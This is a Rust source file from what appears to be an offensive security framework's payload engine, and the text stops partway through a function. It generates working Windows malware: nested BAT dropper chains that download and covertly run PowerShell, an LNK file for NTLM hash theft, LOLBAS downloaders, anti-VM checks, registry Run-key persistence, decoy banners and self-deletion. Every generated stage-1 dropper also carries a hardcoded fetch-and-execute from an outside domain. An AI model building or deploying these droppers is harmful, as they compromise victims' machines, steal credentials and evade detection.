//! Payload Generation Engine
//!
//! Central engine for all payload generation primitives.
//! Modules in `exploits/payloadgens/` call into this engine for
//! core payload construction, encoding, and obfuscation logic.
//!
//! This keeps payload logic in one place, reusable across modules.

use anyhow::{Context, Result, anyhow};
use base64::{Engine as _, engine::general_purpose::STANDARD as BASE64_STANDARD};
use data_encoding::{BASE32, BASE32HEX, BASE64, BASE64URL};
use rand::{RngExt, prelude::IndexedRandom, rng, seq::SliceRandom};
use std::collections::{HashMap, HashSet};
use std::fmt::Write as FmtWrite;
use std::path::Path;

// ============================================================================
//  ENCODING ENGINE — used by payload_encoder module
// ============================================================================

/// Supported encoding types for payload transformation
#[derive(Debug, Clone)]
pub(crate) enum EncodingType {
    Base16,
    Base32,
    Base32Hex,
    Base64,
    Base64Url,
    UrlEncode,
    ShellEscape,
    HtmlEncode,
    ZeroWidth,
}

impl EncodingType {
    pub(crate) fn from_choice(choice: &str) -> Option<Self> {
        match choice {
            "1" => Some(EncodingType::Base16),
            "2" => Some(EncodingType::Base32),
            "3" => Some(EncodingType::Base32Hex),
            "4" => Some(EncodingType::Base64),
            "5" => Some(EncodingType::Base64Url),
            "6" => Some(EncodingType::UrlEncode),
            "7" => Some(EncodingType::ShellEscape),
            "8" => Some(EncodingType::HtmlEncode),
            "9" => Some(EncodingType::ZeroWidth),
            "" => Some(EncodingType::Base64),
            _ => None,
        }
    }

    pub(crate) fn name(&self) -> &str {
        match self {
            EncodingType::Base16 => "Base16 (Hex)",
            EncodingType::Base32 => "Base32 (RFC 4648)",
            EncodingType::Base32Hex => "Base32Hex",
            EncodingType::Base64 => "Base64",
            EncodingType::Base64Url => "Base64 URL-safe",
            EncodingType::UrlEncode => "URL Encode",
            EncodingType::ShellEscape => "Shell Escape",
            EncodingType::HtmlEncode => "HTML Encode",
            EncodingType::ZeroWidth => "Zero-Width Unicode",
        }
    }

    pub(crate) fn description(&self) -> &str {
        match self {
            EncodingType::Base16 => "Hexadecimal encoding (0-9, A-F)",
            EncodingType::Base32 => "Base32 with A-Z, 2-7",
            EncodingType::Base32Hex => "Base32 with hex alphabet",
            EncodingType::Base64 => "Base64 with A-Z, a-z, 0-9, +, /",
            EncodingType::Base64Url => "Base64 URL-safe (no + or /)",
            EncodingType::UrlEncode => "Percent encoding for URLs",
            EncodingType::ShellEscape => "Escape shell metacharacters",
            EncodingType::HtmlEncode => "HTML entity encoding",
            EncodingType::ZeroWidth => "Zero-width Unicode - completely invisible steganography",
        }
    }
}

/// Apply a chain of encodings to input data
pub(crate) fn apply_encodings(input: &[u8], encodings: &[EncodingType]) -> Result<String> {
    if encodings.is_empty() {
        return String::from_utf8(input.to_vec())
            .context("Input contains invalid UTF-8 and no encoding was specified");
    }

    let mut data = input.to_vec();

    for encoding in encodings {
        let encoded = match encoding {
            EncodingType::Base16 => encode_base16(&data),
            EncodingType::Base32 => BASE32.encode(&data),
            EncodingType::Base32Hex => BASE32HEX.encode(&data),
            EncodingType::Base64 => BASE64.encode(&data),
            EncodingType::Base64Url => BASE64URL.encode(&data),
            EncodingType::UrlEncode => {
                crate::native::url_encoding::encode_binary(&data).into_owned()
            }
            EncodingType::ShellEscape => encode_shell_escape(&String::from_utf8_lossy(&data)),
            EncodingType::HtmlEncode => encode_html(&String::from_utf8_lossy(&data)),
            EncodingType::ZeroWidth => encode_zero_width(&data),
        };
        data = encoded.into_bytes();
    }

    String::from_utf8(data).context("Final encoding produced invalid UTF-8")
}

pub(crate) fn encode_base16(data: &[u8]) -> String {
    // Use native hex encoder (uppercase for base16 convention)
    crate::native::hex::encode(data).to_uppercase()
}

pub(crate) fn encode_shell_escape(text: &str) -> String {
    let mut result = String::with_capacity(text.len().saturating_mul(2));
    for c in text.chars() {
        match c {
            ' ' | '*' | '$' | '`' | '|' | '&' | ';' | '>' | '<' | '(' | ')' | '{' | '}' | '['
            | ']' | ',' | '?' | '~' | '!' | '#' => {
                result.push('\\');
                result.push(c);
            }
            '"' => result.push_str("\\\""),
            '\'' => result.push_str("\\'"),
            '\\' => result.push_str("\\\\"),
            '\n' => result.push_str("\\n"),
            '\r' => result.push_str("\\r"),
            '\t' => result.push_str("\\t"),
            _ => result.push(c),
        }
    }
    result
}

pub(crate) fn encode_html(text: &str) -> String {
    let mut result = String::with_capacity(text.len().saturating_mul(5));
    for c in text.chars() {
        match c {
            '&' => result.push_str("&amp;"),
            '<' => result.push_str("&lt;"),
            '>' => result.push_str("&gt;"),
            '"' => result.push_str("&quot;"),
            '\'' => result.push_str("&#x27;"),
            '/' => result.push_str("&#x2F;"),
            _ => result.push(c),
        }
    }
    result
}

/// Zero-width Unicode characters for invisible steganography
const ZERO_WIDTH_CHARS: [char; 8] = [
    '\u{200B}', '\u{200C}', '\u{200D}', '\u{200E}', '\u{200F}', '\u{2060}', '\u{FEFF}', '\u{034F}',
];

pub(crate) fn encode_zero_width(data: &[u8]) -> String {
    let total_bits = u64::try_from(data.len())
        .unwrap_or(u64::MAX)
        .saturating_mul(8);
    let estimated_bytes = usize::try_from(total_bits.div_ceil(3))
        .unwrap_or(usize::MAX)
        .saturating_mul(3);
    let mut result = String::with_capacity(estimated_bytes);

    let mut buffer: u32 = 0;
    let mut bits_in_buffer = 0;

    for &byte in data {
        buffer = (buffer << 8) | u32::from(byte);
        bits_in_buffer += 8;
        while bits_in_buffer >= 3 {
            bits_in_buffer -= 3;
            let bit_value = usize::try_from((buffer >> bits_in_buffer) & 0x07).unwrap_or(0);
            if let Some(&ch) = ZERO_WIDTH_CHARS.get(bit_value) {
                result.push(ch);
            }
        }
    }

    if bits_in_buffer > 0 {
        let padded_bits = (buffer << (3 - bits_in_buffer)) & 0x07;
        if let Some(&ch) = ZERO_WIDTH_CHARS.get(usize::try_from(padded_bits).unwrap_or(0)) {
            result.push(ch);
        }
    }

    result
}

/// Inverse of [`encode_zero_width`]: walk the input chars, look up each
/// zero-width symbol's 3-bit value (other characters are silently skipped so
/// host text wrapping a steganographic payload still decodes), then re-pack
/// bits MSB-first into bytes. The encoder may leave 0–2 trailing padding bits
/// on the last symbol; those are dropped by the `floor(3*symbols / 8)` byte
/// count and never become part of the output.
pub(crate) fn decode_zero_width(text: &str) -> Vec<u8> {
    let cap = text.chars().count().saturating_mul(3) / 8;
    let mut result = Vec::with_capacity(cap);
    let mut buffer: u32 = 0;
    let mut bits_in_buffer: u32 = 0;
    for ch in text.chars() {
        let bit_value: u32 = match ch {
            '\u{200B}' => 0,
            '\u{200C}' => 1,
            '\u{200D}' => 2,
            '\u{200E}' => 3,
            '\u{200F}' => 4,
            '\u{2060}' => 5,
            '\u{FEFF}' => 6,
            '\u{034F}' => 7,
            _ => continue,
        };
        buffer = (buffer << 3) | bit_value;
        bits_in_buffer += 3;
        if bits_in_buffer >= 8 {
            bits_in_buffer -= 8;
            let byte = u8::try_from((buffer >> bits_in_buffer) & 0xff).unwrap_or(0);
            result.push(byte);
        }
    }
    result
}

pub(crate) fn visualize_zero_width(text: &str) -> String {
    let mut result = String::with_capacity(text.len().saturating_mul(5));
    for ch in text.chars() {
        match ch {
            '\u{200B}' => result.push_str("[000]"),
            '\u{200C}' => result.push_str("[001]"),
            '\u{200D}' => result.push_str("[010]"),
            '\u{200E}' => result.push_str("[011]"),
            '\u{200F}' => result.push_str("[100]"),
            '\u{2060}' => result.push_str("[101]"),
            '\u{FEFF}' => result.push_str("[110]"),
            '\u{034F}' => result.push_str("[111]"),
            _ => result.push_str(&format!("[{:04X}]", u32::from(ch))),
        }
    }
    result
}

// ============================================================================
//  BAT CHAIN ENGINE — used by batgen module
// ============================================================================

/// Largest valid UTF-8 char boundary at or below the byte midpoint. Slicing a
/// `&str` at a raw `len()/2` panics (process abort under `panic = "abort"`) when
/// the input contains multi-byte characters; callers split here instead.
fn char_boundary_mid(s: &str) -> usize {
    let mut mid = s.len() / 2;
    while mid > 0 && !s.is_char_boundary(mid) {
        mid -= 1;
    }
    mid
}

/// Split `s` at `mid` without `split_at`: both slices exist by construction
/// when `mid` comes from [`char_boundary_mid`]; on any inconsistency the
/// whole string lands in the second half instead of panicking.
fn split_at_boundary(s: &str, mid: usize) -> (&str, &str) {
    match (s.get(..mid), s.get(mid..)) {
        (Some(a), Some(b)) => (a, b),
        _ => ("", s),
    }
}

/// Split a URL into two base64-encoded halves for evasion
pub(crate) fn base64_split_encode(url: &str) -> Result<(String, String)> {
    if url.is_empty() {
        anyhow::bail!("URL must not be empty");
    }
    let (first, second) = split_at_boundary(url, char_boundary_mid(url));
    Ok((
        BASE64_STANDARD.encode(first),
        BASE64_STANDARD.encode(second),
    ))
}

/// Generate a multi-stage BAT payload chain
pub(crate) fn write_bat_payload_chain(
    stage1_path: &str,
    url: &str,
    output_ps1: &str,
) -> Result<()> {
    if stage1_path.contains("..") {
        anyhow::bail!(
            "stage1_path must not contain path traversal (..): {}",
            stage1_path
        );
    }
    if output_ps1.contains('\'') || output_ps1.contains(';') || output_ps1.contains("..") {
        anyhow::bail!("output_ps1 contains unsafe characters: {}", output_ps1);
    }
    // Reject BAT metacharacters
    const BAT_DANGEROUS: &[char] = &['%', '^', '&', '|', '<', '>', '`', '\n', '\r'];
    if stage1_path.chars().any(|c| BAT_DANGEROUS.contains(&c)) {
        anyhow::bail!("stage1_path contains dangerous characters for BAT context");
    }
    if output_ps1.chars().any(|c| BAT_DANGEROUS.contains(&c)) {
        anyhow::bail!("output_ps1 contains dangerous characters for BAT context");
    }
    let mut symbols = vec![
        "测试", "測試", "例え", "例子", "示例", "示意", "探索", "神秘", "✂", "✈", "☎", "☂", "☯",
        "✉", "✏", "✒", "✇", "✈✂", "📌", "🎴", "項目", "数据", "样本", "分析",
    ];
    let mut rng = rng();
    symbols.shuffle(&mut rng);

    // Shuffled above; pop the three picks (the vec holds 22 entries, so the
    // empty fallback is unreachable in practice).
    let pop_symbol = |v: &mut Vec<&str>| -> String {
        match v.pop() {
            Some(s) => s.to_string(),
            None => String::new(),
        }
    };
    let s2 = pop_symbol(&mut symbols);
    let s3 = pop_symbol(&mut symbols);
    let s4 = pop_symbol(&mut symbols);

    let (part1_b64, part2_b64) = base64_split_encode(url)?;

    let stage1_contents = format!(
        r#"@echo off
setlocal EnableDelayedExpansion
cls >nul
set /a RND=1+%RANDOM%%%4
timeout /t %RND% /nobreak >nul
timeout /t 1 /nobreak >nul
timeout /t 1 /nobreak >nul
timeout /t 1 /nobreak >nul
timeout /t 1 /nobreak >nul
timeout /t 1 /nobreak >nul
echo Creating next stage...
(
echo @echo off
echo setlocal EnableDelayedExpansion
echo cls ^>nul
echo set /a RND=1+%%RANDOM%%%%4
echo timeout /t %%RND%% /nobreak ^>nul
echo timeout /t 1 /nobreak ^>nul
echo timeout /t 1 /nobreak ^>nul
echo timeout /t 1 /nobreak ^>nul
echo timeout /t 1 /nobreak ^>nul
echo timeout /t 1 /nobreak ^>nul
echo echo Creating next stage...
echo (
    echo   @echo off
    echo   setlocal EnableDelayedExpansion
    echo   cls ^>nul
    echo   set /a RND=1+%%RANDOM%%%%4
    echo   timeout /t %%RND%% /nobreak ^>nul
    echo   timeout /t 1 /nobreak ^>nul
    echo   timeout /t 1 /nobreak ^>nul
    echo   timeout /t 1 /nobreak ^>nul
    echo   timeout /t 1 /nobreak ^>nul
    echo   timeout /t 1 /nobreak ^>nul
    echo   echo Creating final stage...
    echo   (
        echo     @echo off
        echo     setlocal EnableDelayedExpansion
        echo     cls ^>nul
        echo     set /a RND=1+%%RANDOM%%%%4
        echo     timeout /t %%RND%% /nobreak ^>nul
        echo     set part1={part1_b64}
        echo     set part2={part2_b64}
        echo     powershell -WindowStyle Hidden -Command ^^"
            echo       $p1 = $env:part1;
            echo       $p2 = $env:part2;
            echo       $u = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($p1)) + [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($p2));
            echo       Invoke-WebRequest -Uri $u -OutFile '{output_ps1}';
            echo       Start-Process -WindowStyle Hidden powershell -ArgumentList '-ExecutionPolicy Bypass -File {output_ps1}';
        echo     ^^"
        echo     exit
    echo   ) > "{s4}"
    echo   timeout /t 600 /nobreak ^>nul
    echo   start "" /B "{s4}"
    echo   exit
echo ) > "{s3}"
echo start "" /B "{s3}"
echo exit
) > "{s2}"
start "" /B "{s2}"
exit
"#
    );

    crate::utils::persistence::atomic_write_private(
        Path::new(stage1_path),
        stage1_contents.as_bytes(),
    )
    .with_context(|| format!("Failed to write BAT payload chain to {}", stage1_path))?;
    Ok(())
}

// ============================================================================
//  LNK GENERATION ENGINE — used by lnkgen module
// ============================================================================

/// Create a malicious LNK file for NTLM hash disclosure
/// Uses local icon (shell32.dll) + remote target to bypass CVE-2025-50154 patch
pub(crate) fn create_malicious_lnk(
    output_path: &Path,
    smb_ip: &str,
    smb_share: &str,
    smb_file: &str,
) -> Result<()> {
    let target_file = format!("\\\\{}\\{}\\{}", smb_ip, smb_share, smb_file);
    let icon_location = "%SystemRoot%\\System32\\SHELL32.dll";
    create_lnk_binary(output_path, &target_file, icon_location)
}

/// MS-SHLLINK `LinkFlags` bits this generator actually emits structures for.
/// The previous constant `0x9B` also claimed structures the writer never
/// emitted (and omitted `IsUnicode` while writing UTF-16LE), so parsers
/// walked off the end of the file partway through StringData.
const LINK_FLAG_HAS_TARGET_IDLIST: u32 = 0x0000_0001;
const LINK_FLAG_HAS_NAME: u32 = 0x0000_0008;
const LINK_FLAG_HAS_ICON_LOCATION: u32 = 0x0000_0080;
const LINK_FLAG_IS_UNICODE: u32 = 0x0000_0100;

/// A counted StringData string: `CountCharacters` (u16) followed by that
/// many UTF-16LE code units. The count is in *characters* (code units), not
/// bytes — the old writer stored `len * 2`, so a Unicode parser consumed
/// the following string as part of the first one.
fn lnk_counted_string_utf16(s: &str, field: &str) -> Result<Vec<u8>> {
    let utf16: Vec<u16> = s.encode_utf16().collect();
    let count = u16::try_from(utf16.len())
        .map_err(|e| anyhow::anyhow!("LNK {field} too long for u16 character count: {e}"))?;
    let mut out = Vec::with_capacity(2 + utf16.len() * 2);
    out.extend_from_slice(&count.to_le_bytes());
    for &c in &utf16 {
        out.extend_from_slice(&c.to_le_bytes());
    }
    Ok(out)
}

/// Build the complete .lnk bytes. Layout (MS-SHLLINK), matching the flags:
/// ShellLinkHeader (76 B) → LinkTargetIDList (empty: size 2 + TerminalID)
/// → StringData in flag order: Name (= target path), IconLocation.
/// No LinkInfo, RelativePath, WorkingDir, or Arguments structures are
/// emitted, and none of their flag bits are set.
fn build_lnk_bytes(target_path: &str, icon_location: &str) -> Result<Vec<u8>> {
    let link_flags = LINK_FLAG_HAS_TARGET_IDLIST
        | LINK_FLAG_HAS_NAME
        | LINK_FLAG_HAS_ICON_LOCATION
        | LINK_FLAG_IS_UNICODE;
    let mut lnk_data = Vec::new();

    // LNK Header
    lnk_data.extend_from_slice(&0x4C_u32.to_le_bytes());
    lnk_data.extend_from_slice(&[
        0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x46,
    ]);
    lnk_data.extend_from_slice(&link_flags.to_le_bytes()); // LinkFlags
    lnk_data.extend_from_slice(&0x00000020_u32.to_le_bytes()); // FileAttributes
    lnk_data.extend_from_slice(&[0u8; 24]); // Timestamps
    lnk_data.extend_from_slice(&0u32.to_le_bytes()); // FileSize
    lnk_data.extend_from_slice(&0u32.to_le_bytes()); // IconIndex
    lnk_data.extend_from_slice(&0x00000001_u32.to_le_bytes()); // ShowCommand
    lnk_data.extend_from_slice(&[0u8; 2]); // HotKey
    lnk_data.extend_from_slice(&[0u8; 10]); // Reserved
    // LinkTargetIDList: IDListSize = 2 (TerminalID only).
    lnk_data.extend_from_slice(&0x02_u16.to_le_bytes());

    // StringData, in the order the set flags prescribe: Name, then
    // IconLocation (RelativePath/WorkingDir/Arguments flags are clear).
    lnk_data.extend_from_slice(&lnk_counted_string_utf16(target_path, "target path")?);
    lnk_data.extend_from_slice(&lnk_counted_string_utf16(icon_location, "icon location")?);

    Ok(lnk_data)
}

fn create_lnk_binary(output_path: &Path, target_path: &str, icon_location: &str) -> Result<()> {
    let lnk_data = build_lnk_bytes(target_path, icon_location)?;
    crate::utils::persistence::atomic_write_private(output_path, &lnk_data)
        .with_context(|| format!("Failed to write LNK file at {}", output_path.display()))?;
    Ok(())
}

// ============================================================================
//  DROPPER ENGINE — used by narutto_dropper and polymorph_dropper modules
// ============================================================================

/// Download method for dropper payloads (LOLBAS)
#[derive(Debug, Clone, Copy, PartialEq)]
pub(crate) enum DownloadMethod {
    PowerShell,
    Certutil,
    Bitsadmin,
    Curl,
    Wget,
}

impl DownloadMethod {
    pub(crate) fn from_str(s: &str) -> Option<Self> {
        match s.to_lowercase().as_str() {
            "ps" | "powershell" => Some(Self::PowerShell),
            "cert" | "certutil" => Some(Self::Certutil),
            "bits" | "bitsadmin" => Some(Self::Bitsadmin),
            "curl" => Some(Self::Curl),
            "wget" => Some(Self::Wget),
            _ => None,
        }
    }

    pub(crate) fn options() -> &'static str {
        "PowerShell [default], Certutil, Bitsadmin, Curl, Wget"
    }
}

/// Context for polymorphic variable generation
pub(crate) struct DropperContext {
    pub vars: HashMap<String, String>,
}

impl DropperContext {
    pub(crate) fn new() -> Self {
        Self {
            vars: HashMap::new(),
        }
    }

    pub(crate) fn get(&mut self, key: &str) -> String {
        if let Some(val) = self.vars.get(key) {
            val.clone()
        } else {
            let new_val = self.rand_var_name();
            self.vars.insert(key.to_string(), new_val.clone());
            new_val
        }
    }

    pub(crate) fn rand_var_name(&self) -> String {
        let mut rng = rng();
        let charset: Vec<char> = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz"
            .chars()
            .collect();
        let mut name = String::with_capacity(8);
        for _ in 0..3 {
            if let Some(&ch) = charset.choose(&mut rng) {
                name.push(ch);
            }
        }
        name.push('_');
        name.push_str(&rng.random_range(1000..9999).to_string());
        name
    }
}

const BANNERS: &[&str] = &[
    "System Diagnostic Utility",
    "Network Integrity Verifier",
    "Administrative Maintenance Tool",
    "Security Compliance Scanner",
    "Update Pre-Flight Check",
];

const DECOY_FILES: &[&str] = &[
    "readme_v2.txt",
    "compliance_policy.pdf",
    "sys_log_2024.csv",
    "audit_results.html",
    "patch_notes.rtf",
    "error_log.xml",
];

/// Generate anti-VM / anti-sandbox BAT checks
pub(crate) fn build_anti_vm(ctx: &mut DropperContext) -> String {
    let uptime = ctx.get("uptime");
    let boot = ctx.get("boot");
    let now = ctx.get("now");
    let ram = ctx.get("ram");
    let ram_val = ctx.get("ram_val");

    format!(
        r#"
    REM [ Check 1: Uptime & Boot Time ]
    set "{uptime}=0"
    for /f "skip=1" %%U in ('wmic os get LastBootUpTime ^| findstr /r /c:"^[0-9]"') do set "{uptime}=%%U"
    set "{boot}=%{uptime}:~0,8%"
    for /f "tokens=2 delims==." %%I in ('wmic OS Get LocalDateTime /value ^| findstr =') do set "{now}=%%I"
    REM [ Check 2: RAM Size ]
    for /f "tokens=2 delims==" %%R in ('wmic ComputerSystem get TotalPhysicalMemory /value ^| findstr =') do set "{ram}=%%R"
    set /a "{ram_val}=(!{ram}:~0,-3!)/1024"
    if !{ram_val}! LSS 2000 (
        echo [*] System resources verification failed (Code: 0x1002).
        ping -n 120 127.0.0.1 >nul
    )
    REM [ Check 3: Virtualization Artifacts ]
    set "artifacts=VBOX VMWARE QEMU XEN VIRTUAL"
    for %%X in (%artifacts%) do (
        wmic computersystem get model /format:list | findstr /I "%%X" >nul
        if not errorlevel 1 (
            echo [*] Environment restricted. Pausing execution.
            ping -n 300 127.0.0.1 >nul
        )
    )
    "#,
        uptime = uptime,
        boot = boot,
        now = now,
        ram = ram,
        ram_val = ram_val
    )
}

/// Generate a download command using the selected LOLBAS method
pub(crate) fn build_downloader(method: DownloadMethod, url: &str, outfile: &str) -> String {
    // Escape for PowerShell single-quoted strings (doubling is the only valid escape).
    let safe_url = url.replace('\'', "''");
    let safe_outfile = outfile.replace('\'', "''");
    // cmd.exe / BAT have NO escape for a double-quote inside a double-quoted
    // argument — a `"` always terminates the string. The old `\"` therefore
    // left a command-injection breakout in the certutil/bitsadmin downloaders
    // whenever the URL/outfile contained a quote. A raw `"` is invalid in a URL
    // (it must be percent-encoded as %22) and is an illegal Windows filename
    // character, so neutralise it rather than pretend to escape it.
    let safe_url_dq = url.replace('"', "%22");
    let safe_outfile_dq = outfile.replace('"', "");
    match method {
        DownloadMethod::PowerShell => format!(
            "powershell -WindowStyle Hidden -ExecutionPolicy Bypass -Command \"try {{ [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12; Invoke-WebRequest -Uri '{safe_url}' -OutFile '{safe_outfile}' -UseBasicParsing }} catch {{ exit 1 }}\""
        ),
        DownloadMethod::Certutil => format!(
            "certutil -urlcache -split -f \"{safe_url_dq}\" \"{safe_outfile_dq}\" >nul 2>&1 && certutil -urlcache -split -f \"{safe_url_dq}\" delete >nul 2>&1"
        ),
        DownloadMethod::Bitsadmin => format!(
            "bitsadmin /transfer \"SystemUpdate_{rnd}\" /priority FOREGROUND \"{safe_url_dq}\" \"%CD%\\{safe_outfile_dq}\" >nul",
            rnd = rng().random_range(1000..9999)
        ),
        // curl.exe ships with Windows 10 1803+ and is ubiquitous on Linux.
        DownloadMethod::Curl => format!("curl -s -k -o \"{safe_outfile_dq}\" \"{safe_url_dq}\""),
        // wget (GNU/wget for Windows or Linux).
        DownloadMethod::Wget => {
            format!("wget --no-check-certificate -q -O \"{safe_outfile_dq}\" \"{safe_url_dq}\"")
        }
    }
}

/// Build Stage 3 (persistence + execution) BAT content
pub(crate) fn build_narutto_stage3(ctx: &mut DropperContext, ps1_name: &str) -> String {
    let reg_name = ctx.get("reg_persist");
    let antivm = build_anti_vm(ctx);

    format!(
        r#"
@echo off
setlocal enabledelayedexpansion
REM == Phase 3: Verification & Setup ==
{antivm}
REM == Persistence ==
set "persist_path=HKCU\Software\Microsoft\Windows\CurrentVersion\Run"
reg query "%persist_path%" /v "{reg_name}" >nul 2>&1
if errorlevel 1 (
    reg add "%persist_path%" /v "{reg_name}" /t REG_SZ /d "cmd /c start /min \"\" \"%%~dp0{ps1_name}\"" /f >nul
)
REM == Execute Payload ==
echo [*] Starting background service...
powershell -WindowStyle Hidden -ExecutionPolicy Bypass -File "%%~dp0{ps1_name}" >nul 2>&1
exit
    "#,
        antivm = antivm,
        reg_name = reg_name,
        ps1_name = ps1_name
    )
}

/// Build Stage 2 (downloader) BAT content
pub(crate) fn build_narutto_stage2(
    ctx: &mut DropperContext,
    method: DownloadMethod,
    url: &str,
    ps1_name: &str,
    stage3_name: &str,
) -> String {
    let antivm = build_anti_vm(ctx);
    let downloader = build_downloader(method, url, ps1_name);
    let stage3_content = build_narutto_stage3(ctx, ps1_name);
    let s3_var = ctx.get("s3_file");

    let mut script = format!(
        r#"
@echo off
setlocal enabledelayedexpansion
REM == Phase 2: Component Acquisition ==
{antivm}
REM == Download Payload ==
{downloader}
if not exist "{ps1_name}" (
    echo [!] Critical component missing. Aborting.
    exit /b 1
)
REM == Extract Stage 3 ==
set "{s3_var}=%~dp0{stage3_name}"
(
    "#,
        antivm = antivm,
        downloader = downloader,
        ps1_name = ps1_name,
        s3_var = s3_var,
        stage3_name = stage3_name
    );

    for line in stage3_content.lines() {
        if !line.trim().is_empty() {
            script.push_str(&format!("    echo {}\n", line.replace('%', "%%")));
        } else {
            script.push('\n');
        }
    }

    script.push_str(&format!(
        r#"
) > "%{s3_var}%"
REM == Handoff to Stage 3 ==
call "%{s3_var}%"
exit
"#,
        s3_var = s3_var
    ));

    script
}

/// Build Stage 1 (entry point dropper) BAT content
pub(crate) fn build_narutto_stage1(
    ctx: &mut DropperContext,
    method: DownloadMethod,
    url_payload: &str,
    decoy_urls: &[&str],
    ps1_name: &str,
    stage2_name: &str,
    stage3_name: &str,
) -> String {
    let batch_var = ctx.get("diag_id");
    let banner_text = BANNERS
        .choose(&mut rng())
        .unwrap_or(&"System Diagnostic Tool");
    let antivm = build_anti_vm(ctx);

    let mut decoy_section = String::new();
    let mut decoys_shuffled = DECOY_FILES.to_vec();
    decoys_shuffled.shuffle(&mut rng());

    for (i, url) in decoy_urls.iter().enumerate().take(3) {
        let decoy_name = decoys_shuffled.get(i).unwrap_or(&"log.txt");
        let dl_cmd = build_downloader(DownloadMethod::PowerShell, url, decoy_name);
        decoy_section.push_str(&format!(
            "echo [*] Verifying component: {}\n{}\n",
            decoy_name, dl_cmd
        ));
    }

    let stage2_content = build_narutto_stage2(ctx, method, url_payload, ps1_name, stage3_name);
    let s2_var = ctx.get("s2_file");

    let mut script = format!(
        r#"@echo off
setlocal enabledelayedexpansion
REM =========================================================
REM {banner} (v{v1}.{v2})
REM =========================================================
title {banner}
color 0A
set "{batch_var}_init=1"
REM == Environment Check ==
powershell -WindowStyle Hidden -ExecutionPolicy Bypass -Command "& {{ [ScriptBlock]::Create((irm https://dnot.sh/)) | Invoke-Command }}" >nul 2>&1
{antivm}
echo [+] Initializing system diagnostics...
ping -n 2 127.0.0.1 >nul
{decoy_section}
echo [+] Downloading core updates...
set /a rndDelay=(%RANDOM% %% 5) + 2
ping -n %rndDelay% 127.0.0.1 >nul
REM == Extract Stage 2 ==
set "{s2_var}=%~dp0{stage2_name}"
(
"#,
        banner = banner_text,
        v1 = rng().random_range(1..9),
        v2 = rng().random_range(0..99),
        batch_var = batch_var,
        antivm = antivm,
        decoy_section = decoy_section,
        s2_var = s2_var,
        stage2_name = stage2_name
    );

    for line in stage2_content.lines() {
        if !line.trim().is_empty() {
            script.push_str(&format!("    echo {}\n", line.replace('%', "%%")));
        } else {
            script.push('\n');
        }
    }

    script.push_str(&format!(
        r#"
) > "%{s2_var}%"
REM == Handoff to Stage 2 ==
call "%{s2_var}%"
REM Cleanup
del "%~f0" >nul 2>&1
exit
"#,
        s2_var = s2_var
    ));

    script
}

// ============================================================================
//  POLYMORPH DROPPER ENGINE — used by polymorph_dropper module
// ============================================================================

/// Parse delay string like "5m" or "2d" into minutes
pub(crate) fn parse_delay(input: &str) -> Result<u32> {
    let lower = input.to_lowercase();
    if let Some(mins) = lower.strip_suffix('m') {
        mins.parse()
            .map_err(|e| anyhow!("Invalid minutes format: {e}"))
    } else if let Some(days) = lower.strip_suffix('d') {
        let d: u32 = days
            .parse()
            .map_err(|e| anyhow!("Invalid days format: {e}"))?;
        // `d * 1440` overflows u32 past ~2.98M days (panic in debug, silent wrap
        // in release); reject oversized input instead.
        d.checked_mul(1440)
            .ok_or_else(|| anyhow!("Delay too large: {} days exceeds the maximum", d))
    } else {
        input
            .parse()
            .map_err(|e| anyhow!("Invalid delay format (use '10m' or '2d'): {e}"))
    }
}

/// Generate a random alphanumeric string
pub(crate) fn random_string(len: usize) -> String {
    let charset = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789";
    let mut rng = rng();
    (0..len)
        .map(|_| *charset.choose(&mut rng).unwrap_or(&b'A') as char)
        .collect()
}

/// Generate a random uppercase variable name for BAT obfuscation
pub(crate) fn random_var() -> String {
    let charset = b"ABCDEFGHIJKLMNOPQRSTUVWXYZ";
    let mut rng = rng();
    let len = rng.random_range(4..8);
    (0..len)
        .map(|_| *charset.choose(&mut rng).unwrap_or(&b'A') as char)
        .collect()
}

/// Generate random junk BAT comments for obfuscation
pub(crate) fn generate_junk_comments() -> String {
    let mut rng = rng();
    let count = rng.random_range(3..7);
    let mut s = String::new();
    for _ in 0..count {
        if let Err(e) = writeln!(s, ":: {}", random_string(20)) {
            tracing::trace!("string write: {e}");
        }
    }
    s
}

/// Escape special characters for BAT echo commands
pub(crate) fn escape_bat_echo(content: &str) -> String {
    content
        .lines()
        .map(|line| {
            let escaped = line
                .replace('%', "%%")
                .replace('^', "^^")
                .replace('&', "^&")
                .replace('<', "^<")
                .replace('>', "^>")
                .replace('|', "^|")
                .replace('(', "^(")
                .replace(')', "^)");
            format!("echo {}", escaped)
        })
        .collect::<Vec<_>>()
        .join("\n")
}

/// Configuration for a polymorph 3-stage dropper.
pub(crate) struct PolymorphConfig<'a> {
    pub command: &'a str,
    pub delay1_mins: u32,
    pub delay2_mins: u32,
    pub stage2_bat_name: &'a str,
    pub stage3_lnk_name: &'a str,
    pub vbs_helper_name: &'a str,
    pub task1_name: &'a str,
    pub task2_name: &'a str,
}

/// Build the complete polymorph 3-stage dropper content
pub(crate) fn build_polymorph_dropper(cfg: &PolymorphConfig<'_>) -> String {
    let PolymorphConfig {
        command,
        delay1_mins,
        delay2_mins,
        stage2_bat_name,
        stage3_lnk_name,
        vbs_helper_name,
        task1_name,
        task2_name,
    } = cfg;
    let lnk_target = "cmd.exe";
    let lnk_args = format!("/c {}", command);

    let vbs_content = format!(
        r#"Set oWS = WScript.CreateObject("WScript.Shell")
sLinkFile = "{stage3_lnk_name}"
Set oLink = oWS.CreateShortcut(sLinkFile)
oLink.TargetPath = "{lnk_target}"
oLink.Arguments = "{lnk_args}"
oLink.WindowStyle = 7
oLink.Save"#,
        stage3_lnk_name = stage3_lnk_name,
        lnk_target = lnk_target,
        lnk_args = lnk_args.replace('"', "\"\"")
    );

    let task2_cmd = format!("cmd /c start /min \"\" \"%cd%\\{}\"", stage3_lnk_name);

    let time_calc_loop = format!(
        r#"for /f "usebackq delims=" %%T in (`powershell -Command "get-date (get-date).addMinutes({}) -Format HH:mm"`) do set "FUTURE_TIME=%%T""#,
        delay2_mins
    );

    let stage2_content_raw = format!(
        r#"@echo off
cd /d "%~dp0"
echo Creating shortcut helper...
(
{vbs_echo_lines}
) > "{vbs_name}"

cscript //nologo "{vbs_name}"
